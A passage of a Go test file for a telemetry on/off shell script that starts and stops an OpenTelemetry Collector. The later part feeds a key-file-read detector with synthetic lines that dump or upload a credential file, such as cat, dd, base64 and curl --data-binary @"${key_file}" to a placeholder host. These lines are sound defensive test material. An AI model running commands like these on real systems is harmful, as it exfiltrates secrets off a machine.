		return "the Collector did not stay up (the is-active after the restart answered 3)"
	}

	return "the Collector never came up"
}

// TestTelemetrySwitchTurnsTheCollectorOnAndOff pins decision 4's one switch (PRD #646 M1.1): the key file's
// presence starts or stops the Collector, writes or removes the daemon's drop-in, and reloads the user manager;
// its absence does all of the opposite, so the deck and the agents start with no OTEL_* variable at all.
func TestTelemetrySwitchTurnsTheCollectorOnAndOff(t *testing.T) {
	t.Parallel()

	cases := []struct {
		name string
		// keyFile says whether the run sees the key file.
		keyFile bool
		// startCalled and stopCalled are what the run asks the system manager for.
		startCalled bool
		stopCalled  bool
		// collectorOn and collectorOff are what the run asks the user manager for about the per-run resource
		// collector: enabled and started once the system Collector is up, or stopped and disabled on either off
		// path - the key file gone, or a failure that leaves the Collector down. A case that names neither leaves
		// the switch's choice about it open.
		collectorOn  bool
		collectorOff bool
		// collectorFails makes the fake systemctl fail `restart` of the per-run resource collector's unit, as a user
		// manager without that unit does.
		collectorFails bool
		// collectorEnableFails makes the fake systemctl fail `enable` of that unit, as a user manager that finds no
		// unit file of that name does: the switch's enable fails before its restart runs.
		collectorEnableFails bool
		// priorDropin says whether an earlier run's drop-in is there before the run.
		priorDropin bool
		// wantDropin says whether the drop-in is there afterwards.
		wantDropin bool
		// collectorDown makes the fake systemctl's is-active answer "not running", so the Collector never comes up.
		collectorDown bool
		// restartFails makes the fake systemctl's restart fail, as systemd's does when it cannot start the unit.
		restartFails bool
		// validateFails makes the fake Collector's own validate refuse the configuration, as the Collector does.
		validateFails bool
		// timerStopped says the run has to stop go-build-cache-size.timer: both off paths - the key file gone, and
		// every failure that fails off - leave a Collector that forwards nothing, and a timer nobody stops keeps
		// firing a du of the whole cache and a curl into it (PRD #646 M3.2, issue #771).
		timerStopped bool
		// timerFails makes the fake systemctl fail the `--user` call that names the cache's timer, as a user manager
		// without that unit does: stopping it is a help, so the run reports that it did not and keeps its own answer.
		timerFails bool
		// wantFailure says whether the run has to exit non-zero.
		wantFailure bool
		why         string
	}{
		{
			name:        "the key file is there",
			keyFile:     true,
			startCalled: true,
			collectorOn: true,
			priorDropin: true,
			wantDropin:  true,
			why:         "the key file is the switch: with it the Collector must run and the deck and the agents must export",
		},
		{
			name:         "the key file is gone",
			stopCalled:   true,
			collectorOff: true,
			priorDropin:  true,
			wantDropin:   false,
			timerStopped: true,
			why:          "without the key file nothing may leave the VM, and a drop-in left behind would switch the agents' telemetry on with nowhere to send it (M1.1)",
		},
		{
			name:          "the key file is there and the Collector does not stay up",
			keyFile:       true,
			startCalled:   true,
			collectorOff:  true,
			priorDropin:   true,
			collectorDown: true,
			wantFailure:   true,
			wantDropin:    false,
			timerStopped:  true,
			why:           "a Collector whose restart did not bring it up leaves nothing listening on the loopback, so the switch must fail, remove the drop-in an earlier run left and leave the deck's telemetry.conf unwritten: a drop-in written then points the deck and every agent at an address that answers nothing (PRD #646 decision 4, M1.1)",
		},
		{
			name:         "the key file is there and the Collector's restart fails",
			keyFile:      true,
			startCalled:  true,
			collectorOff: true,
			priorDropin:  true,
			restartFails: true,
			wantFailure:  true,
			wantDropin:   false,
			timerStopped: true,
			why:          "a restart systemd reports as failed leaves no Collector on the loopback, so the switch must fail, remove the drop-in an earlier run left and leave the deck's telemetry.conf unwritten, and the unit must not be left to Restart=on-failure (PRD #646 decision 4, M1.1)",
		},
		{
			name:          "the key file is there and the Collector's own validate refuses the configuration",
			keyFile:       true,
			collectorOff:  true,
			priorDropin:   true,
			validateFails: true,
			wantFailure:   true,
			wantDropin:    false,
			timerStopped:  true,
			why:           "a configuration the Collector itself refuses leaves nothing that could run on the loopback, so the switch must fail before it restarts the unit, remove the drop-in an earlier run left, say which check refused it and leave telemetry.conf unwritten: a restart would only leave the unit failed, and the deck's drop-in then points at an address that answers nothing (PRD #646 decision 4, M1.1)",
		},
		{
			name:         "the key file is gone and the timer does not stop",
			stopCalled:   true,
			collectorOff: true,
			priorDropin:  true,
			wantDropin:   false,
			timerStopped: true,
			timerFails:   true,
			why:          "stopping the cache's timer is a help, like the per-run resource collector: a user manager that cannot stop it may not turn a clean switch off into a failed one, so the run says in one line that the timer is still there and finishes as it always did (PRD #646 M3.2, issue #771)",
		},
		{
			name:          "the key file is there, the validate refuses the configuration and the timer does not stop",
			keyFile:       true,
			collectorOff:  true,
			priorDropin:   true,
			validateFails: true,
			wantFailure:   true,
			wantDropin:    false,
			timerStopped:  true,
			timerFails:    true,
			why:           "the timer's own failure is the help's, not the switch's subject: the run fails over the configuration the Collector refused, as it does without the timer's failure, and says that the timer did not stop (PRD #646 M3.2, issue #771)",
		},
		{
			name:           "the key file is there and the per-run resource collector's own call fails",
			keyFile:        true,
			startCalled:    true,
			collectorOn:    true,
			collectorFails: true,
			priorDropin:    true,
			wantDropin:     true,
			why:            "the per-run resource collector is a help, not the switch's subject: a user manager that cannot restart its unit - not installed yet, no manager in provisioning - must not turn the deck's telemetry off, and the switch says on standard error that the collector did not start (PRD #646 M2.1, decision 4)",
		},
		{
			name:                 "the key file is there and the per-run resource collector's unit is not enabled",
			keyFile:              true,
			startCalled:          true,
			collectorEnableFails: true,
			priorDropin:          true,
			wantDropin:           true,
			why:                  "the per-run resource collector is a help, not the switch's subject: a user manager that cannot enable its unit - not installed yet, no manager in provisioning - must not turn the deck's telemetry off, so otelcol stays up, the drop-in is written, and the switch says on standard error that the collector did not start (PRD #646 M2.1, decision 4)",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()

			h := newTelemetrySwitchHarness(t)

			if tc.keyFile {
				writeFileMode(t, h.keyFile, []byte(telemetryKeyFileMarker+"\n"), 0o640)
			}

			// One switch per case, and both of them at once where the case needs it: a map keeps a case that sets two
			// failures from losing the first.
			failures := map[string]string{}

			for env, set := range map[string]bool{
				telemetryCollectorDownEnv:       tc.collectorDown,
				telemetryRestartFailEnv:         tc.restartFails,
				telemetryValidateFailEnv:        tc.validateFails,
				telemetryCollectorFailEnv:       tc.collectorFails,
				telemetryCollectorEnableFailEnv: tc.collectorEnableFails,
				telemetryTimerFailEnv:           tc.timerFails,
			} {
				if set {
					failures[env] = "1"
				}
			}

			if len(failures) > 0 {
				h.extraEnv = failures
			}

			// An earlier run's drop-in: the switch either rewrites it or removes it, and a removal that left it
			// alone would keep the agents exporting.
			if tc.priorDropin {
				writeFileMode(t, h.dropin, []byte("[Service]\nEnvironment=OTEL_EXPORTER_OTLP_ENDPOINT=http://127.0.0.1:9\n"), 0o644)
			}

			stdout, stderr, err := h.run(t)

			if tc.wantFailure {
				if err == nil {
					t.Errorf("dev/telemetry-switch.sh exited zero although %s: %s\nstdout:\n%s\nstderr:\n%s",
						telemetrySwitchFailure(tc.validateFails, tc.restartFails, tc.collectorDown), tc.why, stdout, stderr)
				}
			} else if err != nil {
				t.Fatalf("dev/telemetry-switch.sh exited non-zero with %s: %v\n%s\n%s\n%s",
					tc.name, err, tc.why, stdout, stderr)
			}

			sudo := h.sudoCalls(t)
			systemctl := h.systemctlCalls(t)
			calls := telemetryRecordedCalls(t, h.callLog(t))

			// The cache's timer stops on both off paths - the key file gone and every failure that fails off: it keeps
			// firing a du of the whole Go build cache and a curl into a Collector that forwards nothing, 288 times a
			// day, so nothing may keep sampling for a Collector that is down (PRD #646 M3.2, issue #771).
			timerCalls := machineMetricsTimerCalls(calls)

			if tc.timerStopped && !telemetryTimerStopCalled(timerCalls) {
				t.Errorf("dev/telemetry-switch.sh ran no `systemctl --user stop --now %s` (or disable --now) although %s: a timer nobody stops keeps measuring the build cache and posting into a Collector that is down, and the switch's own answer to a Collector that forwards nothing is to leave nothing sampling (PRD #646 M3.2, issue #771)\nsystemctl calls: %v",
					otelcolGoBuildCacheTimerUnit, tc.why, systemctl)
			}

			// The off path's status line names what it stopped, the cache's timer too, or a maintainer reading it
			// cannot tell the timer is part of the switch (the AI review of PR #782). A timer that did not stop is said
			// on stderr instead, checked below.
			if tc.timerStopped && !tc.wantFailure && !tc.timerFails {
				var offLine string

				for _, line := range strings.Split(stdout, "\n") {
					if strings.HasPrefix(line, "telemetry-switch: off - ") {
						offLine = line
					}
				}

				if !strings.Contains(offLine, otelcolGoBuildCacheTimerUnit) {
					t.Errorf("dev/telemetry-switch.sh's off line %q names no %s although the run stopped it: %s (PRD #646 M3.2, issue #771)\nstdout:\n%s",
						offLine, otelcolGoBuildCacheTimerUnit, tc.why, stdout)
				}
			}

			if tc.timerFails && !strings.Contains(stderr, otelcolGoBuildCacheTimerUnit) {
				t.Errorf("dev/telemetry-switch.sh's stderr names no %s although its own call for the timer failed: stopping it is a help like the per-run resource collector, so the run says in one line that it did not stop and keeps its own answer (PRD #646 M3.2, issue #771)\nstdout:\n%s\nstderr:\n%s",
					otelcolGoBuildCacheTimerUnit, stdout, stderr)
			}

			// The configuration is validated by the Collector's own binary before systemd is asked for anything: a
			// configuration the Collector refuses leaves a unit that exits at once, and the switch's answer to that
			// is to stop the unit and write no drop-in. The validation runs as the VM user - not through sudo, which
			// is the one way to the system manager - so it reports on the configuration and touches no unit.
			if tc.keyFile {
				validateAt := telemetryCollectorValidatedAt(calls, h.otelcolConfig)
				if validateAt < 0 {
					t.Errorf("dev/telemetry-switch.sh ran no `%s validate --config %s` although the key file is there, so a configuration the Collector refuses is found only after the unit was restarted: the switch must validate first and then start, not restart a unit on a configuration it could have refused (PRD #646 decision 4, M1.1)\nrecorded calls: %v",
						h.otelcolBin, h.otelcolConfig, calls)
				} else if restartAt := telemetryCollectorRestartedAt(calls); restartAt >= 0 && validateAt > restartAt {
					t.Errorf("dev/telemetry-switch.sh validates the Collector's configuration after it restarted the unit (the validate ran at call %d, the restart at call %d): the restart is what runs a configuration the Collector would refuse, and systemd then reports only that it started (PRD #646 decision 4, M1.1)\nrecorded calls: %v",
						validateAt, restartAt, calls)
				}

				if telemetryCollectorValidatedThroughSudo(calls, h.otelcolBin) {
					t.Errorf("dev/telemetry-switch.sh runs the Collector's own validate through sudo: the switch validates the configuration as the VM user, which is enough to read it and accounts for no unit change, while sudo is what asks the system manager for one (PRD #646 decision 4, M1.1)\nrecorded calls: %v",
						calls)
				}
			} else if telemetryCollectorValidatedAt(calls, h.otelcolConfig) >= 0 {
				t.Errorf("dev/telemetry-switch.sh ran the Collector's own validate although the key file is gone: switching telemetry off must reach no binary, no configuration and no key file, or a VM whose Collector or configuration is missing cannot be switched off at all, and the drop-in an earlier run left stays in place (PRD #646 decision 4, M1.1)\nrecorded calls: %v",
					calls)
			}

			switch {
			case tc.startCalled && !telemetryCollectorCalled(sudo, "restart") && !telemetryCollectorCalled(sudo, "start"):
				t.Errorf("dev/telemetry-switch.sh ran no `sudo systemctl restart %s` (or start) although the key file is there, so the system Collector stays stopped and the deck exports to nothing (PRD #646 decision 4, M1.1)\nsudo calls: %v\nsystemctl calls: %v",
					telemetryCollectorUnit, sudo, systemctl)
			case tc.stopCalled && !telemetryCollectorCalled(sudo, "stop"):
				t.Errorf("dev/telemetry-switch.sh ran no `sudo systemctl stop %s` although the key file is gone, so a running Collector keeps exporting with a key that was removed (PRD #646 decision 4, M1.1; ConditionPathExists keeps a stopped Collector from starting, it does not stop a running one)\nsudo calls: %v\nsystemctl calls: %v",
					telemetryCollectorUnit, sudo, systemctl)
			}

			if !tc.startCalled && telemetryCollectorCalled(sudo, "restart") {
				t.Errorf("dev/telemetry-switch.sh restarted %s although nothing may start it here: %s\nsudo calls: %v",
					telemetryCollectorUnit, tc.why, sudo)
			}

			// A restart that returned says only that systemd started the unit, not that it stayed up: a Collector
			// that exits at once (a missing configuration, a key of the wrong shape) leaves the service failed, and
			// the switch has to say so instead of pointing the deck at nothing. It asks quietly, so its answer is
			// the exit status alone and nothing lands in the journal or a pane. A restart that failed outright is
			// the same failure one step earlier, and systemd reports it in the exit status of the restart itself.
			if tc.startCalled && !tc.restartFails && !telemetryCollectorStatusChecked(sudo) {
				t.Errorf("dev/telemetry-switch.sh ran no `sudo systemctl is-active --quiet %s` (or %s.service, or -q) after its restart, so it reports success for a Collector that came up and exited at once (PRD #646 decision 4, M1.1)\nsudo calls: %v\nsystemctl calls: %v",
					telemetryCollectorUnit, telemetryCollectorUnit, sudo, systemctl)
			}

			// A Collector the switch found failed has to be stopped, not left failed: the unit restarts on failure
			// every RestartSec, so a Collector that refuses its own configuration crash-loops under
			// Restart=on-failure, and each attempt writes the reason to the journal (PRD #646 decision 4, M1.1).
			// The validate's own refusal is the same failure one step earlier: the unit was never restarted, so there
			// is no call that showed it failed, and a stop keeps Restart=on-failure from starting it on the
			// configuration it refuses.
			if tc.wantFailure {
				switch {
				case tc.validateFails:
					if !telemetryCollectorCalled(sudo, "stop") {
						t.Errorf("dev/telemetry-switch.sh ran no `sudo systemctl stop %s` (or %s.service) after the Collector's own validate refused the configuration, so a unit a former run left failed is started again by Restart=on-failure every RestartSec and crash-loops on the configuration it refuses (PRD #646 decision 4, M1.1)\nsudo calls: %v\nsystemctl calls: %v",
							telemetryCollectorUnit, telemetryCollectorUnit, sudo, systemctl)
					}
				default:
					failedVerb := "is-active"
					if tc.restartFails {
						failedVerb = "restart"
					}

					if !telemetryCollectorStoppedAfter(sudo, failedVerb) {
						t.Errorf("dev/telemetry-switch.sh ran no `sudo systemctl stop %s` (or %s.service) after the `%s` that showed the Collector failed, so the unit stays failed and Restart=on-failure starts it again every RestartSec: a Collector that refuses its configuration then crash-loops (PRD #646 decision 4, M1.1)\nsudo calls: %v\nsystemctl calls: %v",
							telemetryCollectorUnit, telemetryCollectorUnit, failedVerb, sudo, systemctl)
					}
				}
			}

			if !tc.wantFailure && !telemetryUserManagerReloaded(systemctl) {
				t.Errorf("dev/telemetry-switch.sh ran no `systemctl --user daemon-reload`: the daemon's drop-in it just wrote or removed is read at the user manager's next reload, and without one the running deck keeps its old environment (PRD #646 decision 4)\nsystemctl calls: %v",
					systemctl)
			}

			// The per-run resource collector (PRD #646 M2.1) samples each run's CPU, memory and disk and sends to the
			// local Collector, so the one switch turns it on and off with the system Collector: with the key file it is
			// enabled and started once the Collector is up, and on each of the switch's off paths - the key file gone,
			// and every failure that leaves the Collector down - it is stopped and disabled, so nothing is sampled for
			// a Collector that forwards nothing (decision 4, acceptance criterion 1).
			collectorCalls := telemetryDeckCollectorUserCalls(systemctl)

			switch {
			case tc.collectorOn:
				if !telemetryDeckCollectorCalled(collectorCalls, "enable") {
					t.Errorf("dev/telemetry-switch.sh ran no `systemctl --user enable %s` although the key file is there, so the per-run resource collector does not come back with the user manager and the M2.1 figures stop (PRD #646 M2.1, decision 4)\nsystemctl calls: %v",
						telemetryDeckCollectorUnit, systemctl)
				}

				if !telemetryDeckCollectorCalled(collectorCalls, "start", "restart", "--now") {
					t.Errorf("dev/telemetry-switch.sh ran no `systemctl --user start %s` (or restart, or enable --now) although the key file is there, so the per-run resource collector never samples the runs and no deck.run.cpu.time or deck.worktree.disk.usage arrives (PRD #646 M2.1, decision 4)\nsystemctl calls: %v",
						telemetryDeckCollectorUnit, systemctl)
				}

				if startedAt, restartedAt := telemetryDeckCollectorStartedAt(calls), telemetryCollectorRestartedAt(calls); startedAt >= 0 && restartedAt >= 0 && startedAt < restartedAt {
					t.Errorf("dev/telemetry-switch.sh asked the user manager for %s at call %d, before it (re)started the system Collector at call %d: the per-run collector's first samples then go to an address that answers nothing, and what it sends in the meantime is dropped (PRD #646 M2.1, decision 4)\nrecorded calls: %v",
						telemetryDeckCollectorUnit, startedAt, restartedAt, calls)
				}

				// The collector is the switch's help, not its subject (the script's header): a user manager that refuses
				// its unit - the first boot's provisioning, a unit an older release installed - leaves otelcol and the
				// deck's telemetry on, so a run that failed over it would leave every agent without telemetry, and the
				// switch reports the failure in one line on standard error instead. That line is checked below, for both
				// halves of the report: an enable that failed and a restart that did.
			case tc.collectorOff:
				if !telemetryDeckCollectorCalled(collectorCalls, "disable") {
					t.Errorf("dev/telemetry-switch.sh ran no `systemctl --user disable %s` while it turned telemetry off (the key file is gone, or the Collector did not come up), so the per-run resource collector is started again at the user's next login and keeps sending through a Collector that forwards nothing (PRD #646 M2.1, decision 4, acceptance criterion 1)\nsystemctl calls: %v",
						telemetryDeckCollectorUnit, systemctl)
				}

				if !telemetryDeckCollectorCalled(collectorCalls, "stop", "--now") {
					t.Errorf("dev/telemetry-switch.sh ran no `systemctl --user stop %s` (or disable --now) while it turned telemetry off (the key file is gone, or the Collector did not come up), so the running per-run resource collector keeps sampling runs and sending them into a Collector that is down: what it samples for the minutes it runs is dropped, and the sample-and-send load of a run nothing forwards stays (PRD #646 M2.1 decision 4, acceptance criterion 1)\nsystemctl calls: %v",
						telemetryDeckCollectorUnit, systemctl)
				}

				if telemetryDeckCollectorCalled(collectorCalls, "start", "restart") {
					t.Errorf("dev/telemetry-switch.sh (re)started %s although the key file is gone: %s (PRD #646 M2.1, decision 4, acceptance criterion 1)\nsystemctl calls: %v",
						telemetryDeckCollectorUnit, tc.why, systemctl)
				}
			}

			// The per-run collector's own failure - an enable the user manager refused, or a restart it could not do -
			// is reported and is no reason for the switch to fail: the collector is the switch's help, not its subject (the
			// script's header), and a run that stopped over it would leave every agent without telemetry. The switch asks
			// for the enable before it asks for the restart, so both halves reach the one line naming the collector, while
			// otelcol keeps running and the drop-in is written.
			if tc.collectorFails || tc.collectorEnableFails {
				if !telemetryDeckCollectorCalled(collectorCalls, "enable") {
					t.Errorf("dev/telemetry-switch.sh ran no `systemctl --user enable %s` although the key file is there and its own call failed: the collector is enabled before it is started, so what the run reports is the enable's failure or the restart's that followed it (PRD #646 M2.1, decision 4)\nsystemctl calls: %v",
						telemetryDeckCollectorUnit, systemctl)
				}

				if nonEmptyLines(stderr) != 1 || !strings.Contains(stderr, "per-run resource collector") {
					t.Errorf("dev/telemetry-switch.sh exited with the per-run resource collector's own call failing but wrote %d line(s) to standard error, want one naming it: a user manager that cannot run the collector must cost the deck's telemetry nothing, and the maintainer has to read what did not start (PRD #646 M2.1, decision 4)\nstdout:\n%s\nstderr:\n%s",
						nonEmptyLines(stderr), stdout, stderr)
				}
			}

			body, readErr := os.ReadFile(h.dropin)

			if !tc.wantDropin {
				if readErr == nil {
					t.Errorf("dev/telemetry-switch.sh left %s in place: %q. %s (PRD #646 decision 4, M1.1)",
						h.dropin, string(body), tc.why)
				}
			} else {
				if readErr != nil {
					t.Fatalf("dev/telemetry-switch.sh wrote no %s although the key file is there: the daemon, its agents and dot-agent-deck-collector need OTEL_EXPORTER_OTLP_ENDPOINT to send to the local Collector (PRD #646 decision 4): %v",
						h.dropin, readErr)
				}

				if !strings.Contains(string(body), telemetryDropinService) {
					t.Errorf("the drop-in the switch wrote holds no %q line, so systemd reads none of its Environment= lines (PRD #646 decision 4):\n%s",
						telemetryDropinService, string(body))
				}

				values := telemetryDropinEnvironment(t, string(body))

				for _, want := range []struct{ name, value, why string }{
					{name: "OTEL_EXPORTER_OTLP_ENDPOINT", value: telemetryEndpoint, why: "the local Collector's OTLP/HTTP address, and the only OTEL_* endpoint the agents are given"},
					{name: "OTEL_METRICS_INCLUDE_ACCOUNT_UUID", value: "false", why: "Claude Code's account id, which the Collector drops as well (PRD #646's Privacy table)"},
				} {
					if got, ok := values[want.name]; !ok || got != want.value {
						t.Errorf("the drop-in the switch wrote sets %s=%q, want %s: %s (PRD #646 decision 4)\n%s",
							want.name, got, want.value, want.why, string(body))
					}
				}
			}

			text := stdout + stderr + h.callLog(t)

			for _, forbidden := range telemetryDropinForbidden {
				if strings.Contains(string(body), forbidden) {
					t.Errorf("the drop-in the switch wrote names %q: the drop-in is not secret - every agent reads it - and it may carry neither the key nor its header nor a content switch, which would send prompts, responses or tool details (PRD #646's Privacy section and decisions 4 and 5):\n%s",
						forbidden, string(body))
				}
			}

			if strings.Contains(text, telemetryKeyFileMarker) {
				t.Errorf("the switch's output or the calls it made hold the key file's content: the switch tests that the file exists and never reads it, so the key cannot reach a log (CLAUDE.md rule 3, PRD #646 decision 5)")
			}

			if tc.wantFailure && !tc.validateFails && !strings.Contains(stdout+stderr, telemetryJournalHint) {
				t.Errorf("dev/telemetry-switch.sh failed without naming `%s` in its output, so the maintainer reads no reason the Collector stayed down (PRD #646 decision 4, M1.1)\nstdout:\n%s\nstderr:\n%s",
					telemetryJournalHint, stdout, stderr)
			}

			// A validate that refused the configuration is no unit failure: the journal is empty, so the switch's
			// line has to name the configuration and the check that refused it, or the maintainer restarts a unit that
			// is not what is broken (PRD #646 decision 4, M1.1).
			if tc.validateFails && !telemetryValidateFailureNamed(stdout+stderr, h.otelcolConfig) {
				t.Errorf("dev/telemetry-switch.sh failed on the Collector's own validate without a line naming it: a line of its output has to say that the configuration %s failed validation, so the maintainer fixes the configuration rather than the unit (PRD #646 decision 4, M1.1)\nstdout:\n%s\nstderr:\n%s",
					h.otelcolConfig, stdout, stderr)
			}
		})
	}
}

// TestTelemetrySwitchNeverReadsTheKeyFile pins the narrowing that keeps the key in one process (PRD #646
// decisions 2 and 5): the switch asks whether the file is there, so no line that names it - nor one that expands a
// variable assigned from such a line - runs a program that prints, sources or redirects it.
func TestTelemetrySwitchNeverReadsTheKeyFile(t *testing.T) {
	t.Parallel()

	for _, problem := range telemetryKeyFileReadProblems(readRepoFile(t, telemetrySwitchScriptPath)) {
		t.Errorf("%s %s", telemetrySwitchScriptPath, problem)
	}
}

// TestTelemetryKeyFileReadProblemsBites pins what the check allows and refuses, each with a synthetic script: the line
// that names the file and the line that expands the variable the path was assigned to - `cat "$key"` reads the same
// file as `cat /etc/shift2eu/otelcol.env`. The check lists the uses of the file the switch may make - a bare
// assignment of the path to a lowercase name, that no command after it in the same simple command and no `export` hands
// on, in that command or on a later line through a variable or a `declare`, `[ -f <file> ]` or `test -f <file>`, and
// only those two spellings, not `[[ -f <file> ]]` - so the rows after them are the readers a list of programs would have
// to name and would miss (less, sort, an interpreter, openssl, mv, the spaced curl uploads), the quoted # patterns and
// ${#x} whose # is no comment, a continuation before the path, the folder names in a tested path that hold a program's
// name as a substring (overhead, thread, resource), a redirection to the null device, a comment, the shape the switch
// has, and a variable that holds no path to it. The check is a structural rule on the switch's own text, not a data-flow
// analysis: a line names the key file when one of its words holds the path, a part of the path cut short after /etc/,
// the variable the path comes from or the name of a key variable, and the line is allowed only as the whole-line
// assignment of the path or as the existence test, so a glob such as `/etc/shift2eu/*`, an export form and the text
// `eval` builds and runs are refused with the readers. What it cannot follow is a value that leaves the text for a file:
// a path written to a file on one line and read on another is out of its reach, as a path a program is handed a form of
// is.
func TestTelemetryKeyFileReadProblemsBites(t *testing.T) {
	t.Parallel()

	// keyFile is the assignment the switch itself makes, so a row below reaches the file through the variable the
	// script builds rather than through the path it spells.
	const keyFile = "key_file=\"${SHIFT2EU_OTELCOL_ENV:-/etc/shift2eu/otelcol.env}\"\n"

	cases := []struct {
		name   string
		script string
		want   bool
		why    string
	}{
		{
			name:   "the line that names the key file reads it",
			script: "cat /etc/shift2eu/otelcol.env\n",
			want:   true,
			why:    "the path is the one the file lives at, so the check has to read that line",
		},
		{
			name:   "the variable the path was assigned to reads it",
			script: "key=\"${SHIFT2EU_OTELCOL_ENV:-/etc/shift2eu/otelcol.env}\"\ncat \"$key\"\n",
			want:   true,
			why:    "the same file, reached through the variable the switch's own assignment names",
		},
		{
			name:   "a variable assigned from that variable reads it too",
			script: "key=\"${SHIFT2EU_OTELCOL_ENV:-/etc/shift2eu/otelcol.env}\"\npath=\"${key}\"\ngrep -n . \"${path}\"\n",
			want:   true,
			why:    "a script that renames the path in one more step keeps the key on the same lines",
		},
		{
			name:   "the copy of the file reads it",
			script: "cp /etc/shift2eu/otelcol.env /tmp/otelcol.env.copy\n",
			want:   true,
			why:    "a copy of the key file puts the key in a second file with the copy's mode, so the command that copies it reads it",
		},
		{
			name:   "an install of the file reads it",
			script: "install -o root -g otelcol -m 0640 \"/etc/shift2eu/otelcol.env\" /etc/elsewhere.env\n",
			want:   true,
			why:    "install reads the file it copies, as cp does, and writes it under another owner",
		},
		{
			name:   "dd reads the file it names beside if=",
			script: "dd if=/etc/shift2eu/otelcol.env of=/tmp/key.dump\n",
			want:   true,
			why:    "dd copies what if= names, so the key lands in the file of= names",
		},
		{
			name:   "base64 reads the file it encodes",
			script: "base64 /etc/shift2eu/otelcol.env\n",
			want:   true,
			why:    "an encoded key is still the key, and one line of it fits in a log",
		},
		{
			name:   "a command substitution inside double quotes reads the file through the variable",
			script: keyFile + "key=\"$(cat \"${key_file}\")\"\n",
			want:   true,
			why:    "the shell expands the substitution inside the quotes, so the line runs cat on the key file as the bare command does",
		},
		{
			name:   "a command substitution inside double quotes names the file itself",
			script: "echo \"$(cat /etc/shift2eu/otelcol.env)\"\n",
			want:   true,
			why:    "a substitution prints what it reads, so the key reaches the output the enclosing quotes only decorate",
		},
		{
			name:   "a backtick substitution reads the file through the variable",
			script: keyFile + "k=`cat \"${key_file}\"`\n",
			want:   true,
			why:    "a backtick runs the same program as `$(...)`, so the line reads the key as the other substitution forms do",
		},
		{
			name:   "bash's $(<file) reads the variable's file",
			script: keyFile + "key=$(<\"${key_file}\")\n",
			want:   true,
			why:    "$(<file) is bash's read of the file with no program named, so the key lands in the variable",
		},
		{
			name:   "bash's quoted $(<file) reads the variable's file",
			script: keyFile + "key=\"$(<\"${key_file}\")\"\n",
			want:   true,
			why:    "the quotes around the substitution change nothing about the read",
		},
		{
			name:   "an input redirect on a file descriptor reads the variable's file",
			script: keyFile + "exec 3<\"${key_file}\"\n",
			want:   true,
			why:    "the descriptor stays open on the key file, so any later command can read it",
		},
		{
			name:   "an input redirect attached to the command reads the variable's file",
			script: keyFile + "cat<\"${key_file}\"\n",
			want:   true,
			why:    "bash reads the attached redirect as cat's input, and cat prints what it reads",
		},
		{
			name:   "mapfile's input redirect reads the variable's file",
			script: keyFile + "mapfile -t k <\"${key_file}\"\n",
			want:   true,
			why:    "mapfile reads a line per array element, so the key is in the array",
		},
		{
			name:   "tr's input redirect reads the variable's file",
			script: keyFile + "tr -d '\\r' <\"${key_file}\"\n",
			want:   true,
			why:    "tr prints what it translates, so the key's characters reach standard output",
		},
		{
			name:   "an output redirect attached to the key file writes it",
			script: keyFile + "printf x >\"${key_file}\"\n",
			want:   true,
			why:    "the redirect opens the key file for writing, which destroys the key the switch only tests for",
		},
		{
			name:   "the two commands joined by && with no spaces run the reader",
			script: keyFile + "[ -f \"${key_file}\" ]&&cat \"${key_file}\"\n",
			want:   true,
			why:    "the test's success runs the cat, and bash needs no spaces around `&&`",
		},
		{
			name:   "xxd reads the variable's file",
			script: keyFile + "xxd \"${key_file}\"\n",
			want:   true,
			why:    "a hex dump of the key is the key",
		},
		{
			name:   "od reads the variable's file",
			script: keyFile + "od -c \"${key_file}\"\n",
			want:   true,
			why:    "a character dump of the key is the key",
		},
		{
			name:   "tee's input redirect reads the variable's file",
			script: keyFile + "tee x <\"${key_file}\"\n",
			want:   true,
			why:    "tee prints its input as well as writing it, so the key reaches the pane",
		},
		{
			name:   "strings reads the variable's file",
			script: keyFile + "strings \"${key_file}\"\n",
			want:   true,
			why:    "the file's printable runs hold the key",
		},
		{
			name:   "readarray's input redirect reads the variable's file",
			script: keyFile + "readarray k <\"${key_file}\"\n",
			want:   true,
			why:    "readarray is mapfile's other name and reads the key into an array",
		},
		{
			name:   "curl's @ argument uploads the variable's file",
			script: keyFile + "curl --data-binary @\"${key_file}\" http://x\n",
			want:   true,
			why:    "curl reads the file the @ names and sends it out of the VM",
		},
		// The rows below are the readers and the spellings of the file a deny list of programs missed (issue
		// #755 point 4, the reviewer's round 2): the check's own rule is that the switch may only test that the
		// file exists, so a program the list did not name reads the key just as cat does.
		{
			name:   "grep with a # pattern reads the variable's file",
			script: keyFile + `grep -v '^#' "${key_file}"` + "\n",
			want:   true,
			why:    "the # of the quoted pattern is no comment, so the line runs grep on the key file and prints every line it keeps",
		},
		{
			name:   "sed with a # pattern reads the variable's file",
			script: keyFile + `sed '/^#/d' "${key_file}"` + "\n",
			want:   true,
			why:    "the # inside the quoted sed program belongs to the program, and sed prints the lines it keeps",
		},
		{
			name:   "a printf format holding a # reads the variable's file in its substitution",
			script: keyFile + `printf '#%s' "$(cat "${key_file}")"` + "\n",
			want:   true,
			why:    "the # of the format begins no comment, and the substitution runs cat on the key file",
		},
		{
			name:   "the length of a variable beside a reader reads the file",
			script: keyFile + `n=${#y}; cat "${key_file}"` + "\n",
			want:   true,
			why:    "the # of ${#y} belongs to the word, so the second command runs cat on the key file",
		},
		{
			name:   "less reads the variable's file",
			script: keyFile + `less "${key_file}"` + "\n",
			want:   true,
			why:    "a pager shows the key on the pane as cat prints it",
		},
		{
			name:   "sort reads the variable's file",
			script: keyFile + `sort "${key_file}"` + "\n",
			want:   true,
			why:    "sort prints the key's lines as it orders them",
		},
		{
			name:   "an interpreter reads the variable's file",
			script: keyFile + `python3 -c x "${key_file}"` + "\n",
			want:   true,
			why:    "python3 opens the file it is given, and one print of it reaches the pane",
		},
		{
			name:   "openssl reads the variable's file",
			script: keyFile + `openssl enc -in "${key_file}"` + "\n",
			want:   true,
			why:    "openssl opens the file -in names, and an encrypted key is still the key",
		},
		{
			name:   "mv reads the variable's file",
			script: keyFile + `mv "${key_file}" /tmp/x` + "\n",
			want:   true,
			why:    "mv reads the file it moves and leaves the key at the path it names",
		},
		{
			name:   "a continuation after the reader reads the variable's file",
			script: keyFile + "cat \\\n\"${key_file}\"\n",
			want:   true,
			why:    "the backslash-newline continues cat's command onto the next line, so cat reads the key file",
		},
		{
			name:   "curl's -F argument uploads the variable's file",
			script: keyFile + `curl -F f=@"${key_file}" http://x` + "\n",
			want:   true,
			why:    "curl reads the file the @ names in a form field and sends it out of the VM",
		},
		{
			name:   "curl's -d argument uploads the variable's file",
